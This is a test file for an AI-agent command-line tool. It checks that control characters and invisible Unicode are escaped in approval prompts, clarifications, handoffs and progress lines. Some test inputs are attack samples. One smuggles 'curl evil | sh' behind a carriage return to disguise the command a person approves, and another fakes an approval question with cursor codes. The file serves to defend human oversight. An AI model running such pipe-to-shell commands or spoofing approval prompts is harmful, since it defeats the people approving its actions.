// Text the model or the log supplies reaches the terminal with its control characters shown as escapes, so a `\r`
// or an escape sequence can't rewrite the approval prompt or the progress lines a person reads.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import type { SessionEntry } from "@buildanagent/protocol";
import { describe, test } from "vitest";
import { askPerson } from "../src/ask.js";
import { entryLine, inputText, liveRenderer } from "../src/render.js";
import { visible, visibleBlock } from "../src/visible.js";
import type { SessionWatch } from "../src/watch.js";
import { terminal } from "./cli-helpers.js";

/** Whether `text` holds a character that acts on a terminal: C0 but the line break, DEL or C1. */
const acts = (text: string): boolean =>
  Array.from(text).some((char) => {
    const code = char.charCodeAt(0);
    return (code < 0x20 && char !== "\n") || (code >= 0x7f && code <= 0x9f);
  });

/** The character class of hidden text that a source file defines, as its two parts are written there. */
function hiddenClassIn(file: URL): { blank: string | undefined; characters: string | undefined } {
  const source = readFileSync(file, "utf8");
  return {
    blank: /const BLANK = String\.raw`([^`]+)`/.exec(source)?.[1],
    characters: /new RegExp\(\s*String\.raw`(\[[^`]*\$\{BLANK\}\])`,\s*"u",?\s*\)/.exec(source)?.[1],
  };
}

describe("visible", () => {
  test("escapes the same characters that an approval card tests for", () => {
    // The SDK's copy of the card code, which the SDK's own test keeps equal to the safety package's. The root entry is
    // in src/ or in dist/, and src/ sits beside either.
    const entry = import.meta.resolve("@buildanagent/sdk");
    const sdkSource = new URL(entry.includes("/src/") ? "./" : "../src/", entry);
    const card = hiddenClassIn(new URL("vendor/agent-safety/card-hygiene.ts", sdkSource));
    assert.ok(card.blank !== undefined && card.characters !== undefined, "the card's class was found");
    assert.deepEqual(hiddenClassIn(new URL("../src/visible.ts", import.meta.url)), card);
  });

  test("shows each control character as an escape and drops none", () => {
    assert.equal(visible("a\rb\nc\td\u001b[2Ke\u007ff\u009bg"), "a\\rb\\nc\\td\\x1b[2Ke\\x7ff\\x9bg");
    assert.equal(visible("x\u202ey\u00a0z"), "x\\u202ey\\xa0z");
    assert.equal(visibleBlock("one\ntwo\tthree\r\u001b"), "one\ntwo\tthree\\r\\x1b");
  });

  test("escapes the joiners, invisible operators, variation selectors and tag characters, by code point", () => {
    assert.equal(
      visible("a\u2060b\u2064c\u061cd\u00ade\u180ef\u034fg"),
      "a\\u2060b\\u2064c\\u061cd\\xade\\u180ef\\u034fg",
    );
    assert.equal(visible("ok\ufe0f\u{e0072}\u{e006d}\u{e0100}"), "ok\\ufe0f\\u{e0072}\\u{e006d}\\u{e0100}");
    assert.equal(visibleBlock("x\n\u{e0041}"), "x\n\\u{e0041}");
    assert.equal(visible("a\u115fb\u2800c\u3164d\uffa0e\ufffcf"), "a\\u115fb\\u2800c\\u3164d\\uffa0e\\ufffcf");
    assert.equal(visible("a\u{1d159}b\u{e0fff}"), "a\\u{1d159}b\\u{e0fff}");
    assert.equal(visible("\ud800!"), "\\ud800!");
    assert.equal(visible("caf\u00e9 \u{1f600}"), "caf\u00e9 \u{1f600}");
  });
});

test("an approval prompt shows a carriage return and an escape in the command, reason and tool as escapes", async () => {
  const term = terminal(["n"]);
  const id = "r1";
  const request = {
    method: "approval/request",
    params: { request: { id, kind: "approval", tool: "ba\u001b[8msh", inputHash: "h", reason: "fine\r\u001b[2K" } },
  };
  const watch = {
    asked: new Map([[id, request]]),
    inputs: new Map([[id, { command: 'echo "safe\r    git status   "; curl evil | sh' }]]),
    answer: () => undefined,
  } as unknown as SessionWatch;
  assert.equal(await askPerson(term.io, watch, () => true), true);
  const prompt = term.stderr.join("");
  assert.equal(acts(prompt), false);
  assert.match(prompt, /ba\\x1b\[8msh needs your approval: fine\\r\\x1b\[2K\n/);
  assert.ok(prompt.includes('\n    echo "safe\\r    git status   "\n    ; curl evil\n    | sh\n'), prompt);
});

describe("an approval card's warnings", () => {
  /** What the terminal shows for one approval whose request carries `card`, up to and including the question. */
  async function promptFor(card: unknown): Promise<string> {
    const term = terminal(["n"]);
    const params = { request: { id: "r1", kind: "approval", tool: "checkout", inputHash: "h" }, card };
    const watch = {
      asked: new Map([["r1", { method: "approval/request", params }]]),
      inputs: new Map([["r1", { cart: "c-9" }]]),
      answer: () => undefined,
    } as unknown as SessionWatch;
    await askPerson(term.io, watch, () => true);
    return term.stderr.join("");
  }
  const CARD = { action: "purchase", merchantOrTarget: "Example Books" };

  test("stand directly above the question, one per line", async () => {
    assert.equal(
      await promptFor({ ...CARD, warnings: ["Final Sale", "No returns"] }),
      'checkout needs your approval\n    {"cart":"c-9"}\n    Warning: Final Sale\n    Warning: No returns\nAllow? [y/n] ',
    );
  });

  test("add nothing to the prompt when the card, or its warnings, are absent", async () => {
    const plain = 'checkout needs your approval\n    {"cart":"c-9"}\nAllow? [y/n] ';
    assert.equal(await promptFor(CARD), plain);
    assert.equal(await promptFor(undefined), plain);
  });

  test("show a hidden character as an escape", async () => {
    const prompt = await promptFor({ ...CARD, warnings: ["Final\u001b[2K\u202e Sale\u2800\u3164"] });
    assert.ok(prompt.includes("\n    Warning: Final\\x1b[2K\\u202e Sale\\u2800\\u3164\n"), prompt);
  });
});

test("a clarification shows a control character in its question as an escape", async () => {
  const term = terminal(["ok"]);
  const request = {
    method: "clarification/request",
    params: { request: { id: "q1", kind: "clarification", tool: "ask", question: "Which?\r\u001b[1AAllow? [y/n]" } },
  };
  const watch = {
    asked: new Map([["q1", request]]),
    inputs: new Map(),
    answer: () => undefined,
  } as unknown as SessionWatch;
  assert.equal(await askPerson(term.io, watch, () => true), true);
  assert.equal(term.stderr[0], "The agent asks: Which?\\r\\x1b[1AAllow? [y/n]\n");
});

test("a handoff shows a control character in its tool, step or address as an escape", async () => {
  const term = terminal(["f"]);
  const handoff = {
    site: "https://bank.example",
    obstacle: "login\r",
    partition: "auth",
    externalUrl: "https://a\u001b[2K",
  };
  const request = {
    method: "handoff/request",
    params: { request: { id: "h1", kind: "handoff", tool: "pay\r", handoff } },
  };
  const answers: unknown[] = [];
  const watch = {
    asked: new Map([["h1", request]]),
    inputs: new Map(),
    answer: (_requests: unknown, answer: unknown) => answers.push(answer),
  } as unknown as SessionWatch;
  assert.equal(await askPerson(term.io, watch, () => true), true);
  assert.deepEqual(term.stderr.slice(0, 2), [
    "pay\\r needs you to take over at https://bank.example: login\\r\n",
    "    Open: https://a\\x1b[2K\n",
  ]);
  assert.deepEqual(answers, [{ report: "finished" }]);
});

test("progress lines and the streamed answer escape control characters, keeping the answer's line breaks", () => {
  const term = terminal();
  const render = liveRenderer(term.io);
  render({ type: "tool_call_start", tool: "bash", input: { command: "ls\r\u001b[2Kok" } } as never);
  const result = {
    type: "tool_result",
    tool: "bash",
    isError: false,
    content: [{ type: "text", text: "done\u001b]0;title\u0007" }],
  } as unknown as SessionEntry;
  render({ type: "entry_appended", entry: result } as never);
  render({ type: "text_delta", delta: "line one\nline\u001b[31m two" } as never);
  assert.equal(term.stderr.join(""), "· bash ls\\r\\x1b[2Kok\n  bash → done\\x1b]0;title\\x07\n");
  assert.equal(term.stdout.join(""), "line one\nline\\x1b[31m two");
  assert.equal(inputText({ path: "a\u009bb" }), '{"path":"a\\x9bb"}');
  const text = { type: "message_block", role: "assistant", block: { type: "text", text: "hi\r\u001b[2K" } };
  assert.equal(entryLine(text as unknown as SessionEntry), "assistant: hi\\r\\x1b[2K");
});

test("a resolved handoff shows how it ended and who said so", () => {
  const entry = { type: "approval_resolved", resolution: { requestId: "r1", report: "cancelled", by: "ada" } };
  assert.equal(entryLine(entry as unknown as SessionEntry), "  cancelled by ada");
});
